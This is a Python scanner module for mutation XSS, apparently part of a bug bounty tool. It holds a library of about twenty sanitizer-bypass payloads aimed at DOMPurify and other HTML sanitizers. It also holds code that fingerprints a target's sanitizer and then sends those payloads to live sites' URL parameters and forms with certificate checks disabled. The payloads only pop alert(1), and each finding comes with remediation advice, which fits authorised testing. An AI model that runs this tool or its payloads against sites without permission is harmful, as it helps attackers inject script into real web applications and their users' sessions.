"""
Bug Bounty Agent - Mutation XSS (mXSS) Scanner
#5 technique of 2024 — bypasses DOMPurify and other HTML sanitizers.
mXSS exploits browser HTML parsing mutations: input that looks safe to the sanitizer
but mutates into executable JS when the browser re-parses it.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

import asyncio
import logging
import re
import urllib.parse

import httpx

from config import REQUEST_TIMEOUT, USER_AGENTS, MAX_CONCURRENT

logger = logging.getLogger(__name__)


# ──────────────────────────────────────────────
# mXSS PAYLOAD LIBRARY
# These payloads exploit browser HTML parsing quirks that sanitizers miss
# ──────────────────────────────────────────────

MXSS_PAYLOADS = [
    # Namespace confusion (SVG/MathML -> HTML context switch)
    {
        "name": "svg_namespace_confusion",
        "payload": '<svg><style><![CDATA[</style><img src=x onerror=alert(1)>]]></style></svg>',
        "bypass_type": "namespace_switch",
        "targets": ["DOMPurify < 3.x"],
        "description": "SVG namespace treats CDATA as valid; browser re-parses as HTML",
    },
    {
        "name": "math_namespace_confusion",
        "payload": '<math><mtext><table><mglyph><style><!--</style><img title="--><img src=x onerror=alert(1)>">',
        "bypass_type": "namespace_switch",
        "targets": ["DOMPurify", "sanitize-html"],
        "description": "MathML/HTML namespace confusion via mglyph integration point",
    },
    {
        "name": "svg_foreignobject",
        "payload": '<svg><foreignObject><body><img src=x onerror=alert(1)></body></foreignObject></svg>',
        "bypass_type": "namespace_switch",
        "targets": ["generic sanitizers"],
        "description": "foreignObject creates HTML parsing context inside SVG",
    },
    # Nesting depth mutations
    {
        "name": "deep_nesting_mutation",
        "payload": '<form><math><mtext></form><form><mglyph><style></math><img src=x onerror=alert(1)>',
        "bypass_type": "nesting_mutation",
        "targets": ["DOMPurify 2.x"],
        "description": "Deep form nesting causes tree mutation during re-serialization",
    },
    {
        "name": "table_form_mutation",
        "payload": '<table><colgroup></table><form><a href="javascript:alert(1)">click</a>',
        "bypass_type": "nesting_mutation",
        "targets": ["DOMPurify"],
        "description": "Table auto-close + form foster-parenting mutation",
    },
    # Encoding mutations
    {
        "name": "backslash_escape_mutation",
        "payload": '<div title="\\"><img src=x onerror=alert(1)//">',
        "bypass_type": "encoding",
        "targets": ["server-side sanitizers"],
        "description": "Backslash treated differently by parser vs serializer",
    },
    {
        "name": "null_byte_mutation",
        "payload": '<img src=x onerror\x00=alert(1)>',
        "bypass_type": "encoding",
        "targets": ["regex-based sanitizers"],
        "description": "Null byte in attribute name stripped by browser",
    },
    # Comment mutations
    {
        "name": "comment_mutation_1",
        "payload": '<!--><img src=x onerror=alert(1)>-->',
        "bypass_type": "comment",
        "targets": ["sanitizers using innerHTML"],
        "description": "Bogus comment opening treated differently across contexts",
    },
    {
        "name": "comment_mutation_2",
        "payload": '<![><img src=x onerror=alert(1)>',
        "bypass_type": "comment",
        "targets": ["generic sanitizers"],
        "description": "Invalid markup declaration treated as comment by sanitizer but not browser",
    },
    # Custom element mutations
    {
        "name": "custom_element_mutation",
        "payload": '<x-element><template><img src=x onerror=alert(1)></template></x-element>',
        "bypass_type": "custom_element",
        "targets": ["DOMPurify with FORCE_BODY"],
        "description": "Template content not sanitized in custom element context",
    },
    # Style/script context confusion
    {
        "name": "style_context_escape",
        "payload": r'<style><\/style><img src=x onerror=alert(1)>',
        "bypass_type": "context_escape",
        "targets": ["server-side sanitizers"],
        "description": "Escaped closing tag in style parsed differently",
    },
    {
        "name": "noscript_mutation",
        "payload": '<noscript><img src=x onerror=alert(1)></noscript>',
        "bypass_type": "context_escape",
        "targets": ["DOMPurify (scripting disabled)"],
        "description": "noscript content parsed differently based on scripting flag",
    },
    # Attribute mutations
    {
        "name": "attribute_mutation_1",
        "payload": '<a href="&#x6A;avascript:alert(1)">click</a>',
        "bypass_type": "attribute",
        "targets": ["regex-based sanitizers"],
        "description": "HTML entity in javascript: protocol",
    },
    {
        "name": "attribute_mutation_2",
        "payload": '<a href="j\navascript:alert(1)">click</a>',
        "bypass_type": "attribute",
        "targets": ["regex-based sanitizers"],
        "description": "Newline in javascript: protocol ignored by browser",
    },
    {
        "name": "attribute_mutation_3",
        "payload": '<a href="javas\tcript:alert(1)">click</a>',
        "bypass_type": "attribute",
        "targets": ["regex-based sanitizers"],
        "description": "Tab character in protocol",
    },
    # DOMPurify-specific bypasses (2024)
    {
        "name": "dompurify_bypass_2024_1",
        "payload": '<math><mi><table><mglyph><style><!--</style><img title="--><img src=1 onerror=alert(1)>">',
        "bypass_type": "dompurify",
        "targets": ["DOMPurify < 3.1.3"],
        "description": "2024 DOMPurify bypass via MathML integration point + comment mutation",
    },
    {
        "name": "dompurify_bypass_2024_2",
        "payload": '<form><math><mtext></form><form><mglyph><svg><mtext><style><path id="</style><img onerror=alert(1) src>">',
        "bypass_type": "dompurify",
        "targets": ["DOMPurify < 3.1.0"],
        "description": "Nested form + MathML + SVG namespace triple confusion",
    },
    {
        "name": "dompurify_clobbering",
        "payload": '<form id="DOMPurify"><input name="removed"><img src=x onerror=alert(1)></form>',
        "bypass_type": "dom_clobbering",
        "targets": ["DOMPurify (DOM clobbering)"],
        "description": "DOM clobbering DOMPurify's internal references",
    },
    # Additional mutation vectors
    {
        "name": "p_in_button_mutation",
        "payload": '<button><p><svg><style></button><img src=x onerror=alert(1)></style></svg></p></button>',
        "bypass_type": "nesting_mutation",
        "targets": ["DOMPurify"],
        "description": "Button auto-close + SVG style context mutation",
    },
    {
        "name": "select_optgroup_mutation",
        "payload": '<select><optgroup></select><img src=x onerror=alert(1)>',
        "bypass_type": "nesting_mutation",
        "targets": ["server-side sanitizers"],
        "description": "Select auto-close foster-parents the img",
    },
]

# Sanitizer detection patterns
SANITIZER_INDICATORS = {
    "dompurify": [
        r"DOMPurify", r"dompurify", r"purify\.min\.js",
        r"createDOMPurify", r"DOMPurify\.sanitize",
    ],
    "sanitize_html": [
        r"sanitize-html", r"sanitizeHtml",
    ],
    "xss_filters": [
        r"xss-filters", r"xssFilters",
    ],
    "bleach": [
        r"bleach", r"bleach\.clean",
    ],
    "js_xss": [
        r"js-xss", r"filterXSS",
    ],
    "angular_sanitize": [
        r"\$sce", r"ng-bind-html", r"\$sanitize",
        r"angular.*sanitize",
    ],
    "react_dangerously": [
        r"dangerouslySetInnerHTML", r"__html",
    ],
    "generic_innerhtml": [
        r"\.innerHTML\s*=", r"\.outerHTML\s*=",
        r"document\.write\(", r"insertAdjacentHTML",
    ],
}


async def _detect_sanitizer(client: httpx.AsyncClient, base_url: str, js_files: list = None) -> dict:
    """Detect which HTML sanitizer is in use."""
    result = {"detected": [], "innerHTML_usage": False, "js_analyzed": 0}

    # Check main page
    try:
        resp = await client.get(base_url, timeout=REQUEST_TIMEOUT)
        body = resp.content.decode("utf-8", errors="replace")

        for sanitizer, patterns in SANITIZER_INDICATORS.items():
            for pat in patterns:
                if re.search(pat, body, re.I):
                    if sanitizer not in result["detected"]:
                        result["detected"].append(sanitizer)
                    break
    except Exception:
        pass

    # Check JS files for sanitizer usage
    if js_files:
        for js_url in js_files[:10]:
            try:
                if not js_url.startswith("http"):
                    js_url = f"{base_url}/{js_url.lstrip('/')}"
                resp = await client.get(js_url, timeout=8)
                js_content = resp.content.decode("utf-8", errors="replace")[:50000]
                result["js_analyzed"] += 1

                for sanitizer, patterns in SANITIZER_INDICATORS.items():
                    for pat in patterns:
                        if re.search(pat, js_content, re.I):
                            if sanitizer not in result["detected"]:
                                result["detected"].append(sanitizer)
                            break

                # Check for innerHTML usage (potential mXSS sink)
                if re.search(r"\.innerHTML\s*=|insertAdjacentHTML|document\.write", js_content):
                    result["innerHTML_usage"] = True
            except Exception:
                continue

    return result


async def _test_mxss_reflection(
    client: httpx.AsyncClient,
    url: str,
    param: str,
    payload_info: dict,
) -> dict | None:
    """Test if an mXSS payload survives sanitization and reflects."""
    payload = payload_info["payload"]

    try:
        # URL-encode the payload
        encoded = urllib.parse.quote(payload, safe="")
        test_url = f"{url}?{param}={encoded}"

        resp = await client.get(test_url, timeout=REQUEST_TIMEOUT)
        body = resp.content.decode("utf-8", errors="replace")

        # Check for reflection
        reflection_checks = [
            payload,  # exact reflection
            payload.replace('"', '&quot;'),  # HTML-encoded
            payload.replace('<', '&lt;'),  # escaped
        ]

        reflected = False
        sanitized = False
        partial_reflection = False

        for check in reflection_checks:
            if check in body:
                reflected = True
                break

        # Check for partial reflection (sanitizer modified but didn't remove)
        # Look for key mXSS trigger elements
        if not reflected:
            trigger_elements = ["<svg", "<math", "<mtext", "<mglyph", "foreignObject", "<template"]
            for elem in trigger_elements:
                if elem.lower() in body.lower() and param in (url + body):
                    partial_reflection = True
                    break

        # Check if onerror/javascript survived (the actual exploit)
        exploit_survived = bool(re.search(
            r'onerror\s*=|javascript\s*:|<script|<img[^>]+src\s*=\s*x',
            body, re.I
        ))

        if reflected and exploit_survived:
            return {
                "type": "mXSS (Mutation XSS)",
                "severity": "critical",
                "location": test_url,
                "evidence": (
                    f"mXSS payload '{payload_info['name']}' reflected with executable context. "
                    f"Bypass type: {payload_info['bypass_type']}. "
                    f"Targets: {', '.join(payload_info['targets'])}"
                ),
                "payload": payload,
                "remediation": (
                    f"Update sanitizer. {payload_info['description']}. "
                    "Use Content-Security-Policy with strict nonce-based script-src."
                ),
                "confidence": 85,
                "mxss_type": payload_info["bypass_type"],
            }
        elif reflected and not exploit_survived:
            return {
                "type": "mXSS Partial Reflection",
                "severity": "medium",
                "location": test_url,
                "evidence": (
                    f"mXSS payload '{payload_info['name']}' reflected but exploit payload stripped. "
                    f"Sanitizer active but may be bypassable with variants."
                ),
                "payload": payload,
                "remediation": "Review sanitizer configuration. Test with more mXSS variants.",
                "confidence": 45,
                "mxss_type": payload_info["bypass_type"],
            }
        elif partial_reflection:
            return {
                "type": "mXSS Sink Detected",
                "severity": "low",
                "location": test_url,
                "evidence": f"mXSS trigger elements partially reflected. Potential mutation sink at {param}.",
                "payload": payload,
                "remediation": "Investigate HTML rendering of user input at this endpoint.",
                "confidence": 30,
                "mxss_type": payload_info["bypass_type"],
            }

    except Exception:
        pass

    return None


# ──────────────────────────────────────────────
# POST-BASED mXSS TESTING
# ──────────────────────────────────────────────

async def _test_mxss_post(
    client: httpx.AsyncClient,
    url: str,
    param: str,
    payload_info: dict,
) -> dict | None:
    """Test mXSS via POST request (for form submissions, WYSIWYG editors)."""
    payload = payload_info["payload"]

    try:
        # Try JSON POST
        resp = await client.post(
            url,
            json={param: payload},
            timeout=REQUEST_TIMEOUT,
        )
        body = resp.content.decode("utf-8", errors="replace")

        if payload in body or payload_info["name"] in body:
            exploit_survived = bool(re.search(r'onerror\s*=|javascript\s*:|<script', body, re.I))
            if exploit_survived:
                return {
                    "type": "mXSS via POST",
                    "severity": "critical",
                    "location": url,
                    "evidence": f"mXSS payload '{payload_info['name']}' reflected in POST response with executable context.",
                    "payload": payload,
                    "remediation": f"Sanitize POST body HTML. {payload_info['description']}",
                    "confidence": 80,
                    "mxss_type": payload_info["bypass_type"],
                }

        # Try form-encoded POST
        resp = await client.post(
            url,
            data={param: payload},
            timeout=REQUEST_TIMEOUT,
        )
        body = resp.content.decode("utf-8", errors="replace")

        if payload in body:
            exploit_survived = bool(re.search(r'onerror\s*=|javascript\s*:|<script', body, re.I))
            if exploit_survived:
                return {
                    "type": "mXSS via POST (form)",
                    "severity": "critical",
                    "location": url,
                    "evidence": f"mXSS payload '{payload_info['name']}' reflected in form POST response.",
                    "payload": payload,
                    "remediation": f"Sanitize form HTML input. {payload_info['description']}",
                    "confidence": 80,
                    "mxss_type": payload_info["bypass_type"],
                }
    except Exception:
        pass

    return None


# ──────────────────────────────────────────────
# MAIN ENTRY POINT
# ──────────────────────────────────────────────

async def hunt_mxss(domain: str, parameters: list = None, forms: list = None, js_files: list = None) -> dict:
    """
    Full mXSS scan. Detects sanitizers, tests mutation payloads, checks for
    namespace confusion, nesting mutations, and DOMPurify-specific bypasses.
    """
    results = {
        "findings": [],
        "tested": 0,
        "sanitizer_info": {},
        "payloads_tested": 0,
    }

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False, timeout=8) as c:
            await c.get(base_url)
    except Exception:
        base_url = f"http://{domain}"

    async with httpx.AsyncClient(
        verify=False,
        follow_redirects=True,
        timeout=REQUEST_TIMEOUT,
        headers={"User-Agent": USER_AGENTS[0]},
    ) as client:

        # 1. Detect sanitizer in use
        sanitizer_info = await _detect_sanitizer(client, base_url, js_files)
        results["sanitizer_info"] = sanitizer_info

        # 2. Select payloads based on detected sanitizer
        payloads_to_test = MXSS_PAYLOADS.copy()
        if sanitizer_info["detected"]:
            # Prioritize payloads targeting the detected sanitizer
            targeted = [p for p in payloads_to_test if any(
                s in " ".join(p["targets"]).lower()
                for s in sanitizer_info["detected"]
            )]
            others = [p for p in payloads_to_test if p not in targeted]
            payloads_to_test = targeted + others

        # 3. Test mXSS on parameters
        if parameters:
            for param_info in parameters[:15]:
                url = param_info.get("url", f"{base_url}/")
                param = param_info.get("param", param_info.get("name", "q"))
                if not param:
                    continue

                for payload_info in payloads_to_test[:12]:
                    finding = await _test_mxss_reflection(client, url, param, payload_info)
                    results["payloads_tested"] += 1
                    results["tested"] += 1

                    if finding:
                        results["findings"].append(finding)
                        if finding["severity"] == "critical":
                            break  # Found critical, move to next param

        # 4. Test mXSS on forms
        if forms:
            for form in forms[:10]:
                form_url = form.get("action", form.get("url", base_url))
                if not form_url.startswith("http"):
                    form_url = f"{base_url}/{form_url.lstrip('/')}"

                fields = form.get("fields", form.get("inputs", []))
                for field in fields[:5]:
                    field_name = field.get("name", field.get("param", ""))
                    if not field_name:
                        continue

                    for payload_info in payloads_to_test[:8]:
                        finding = await _test_mxss_post(client, form_url, field_name, payload_info)
                        results["payloads_tested"] += 1
                        results["tested"] += 1

                        if finding:
                            results["findings"].append(finding)
                            if finding["severity"] == "critical":
                                break

        # 5. Report sanitizer usage with innerHTML (potential mXSS sink)
        if sanitizer_info["innerHTML_usage"]:
            results["findings"].append({
                "type": "innerHTML Sink Detected",
                "severity": "info",
                "location": base_url,
                "evidence": (
                    f"innerHTML/insertAdjacentHTML usage detected. "
                    f"Sanitizers: {', '.join(sanitizer_info['detected']) or 'none detected'}. "
                    f"JS files analyzed: {sanitizer_info['js_analyzed']}"
                ),
                "payload": "innerHTML is the primary mXSS sink",
                "remediation": "Use textContent instead of innerHTML. If HTML is needed, use DOMPurify 3.x+.",
                "confidence": 30,
            })

    return results


if __name__ == "__main__":
    import sys
    target = sys.argv[1] if len(sys.argv) > 1 else "example.com"
    result = asyncio.run(hunt_mxss(target))
    print(f"Findings: {len(result['findings'])}, Sanitizer: {result['sanitizer_info']}")
    for f in result["findings"]:
        print(f"  [{f['severity'].upper()}] {f['type']}: {f['evidence'][:80]}")
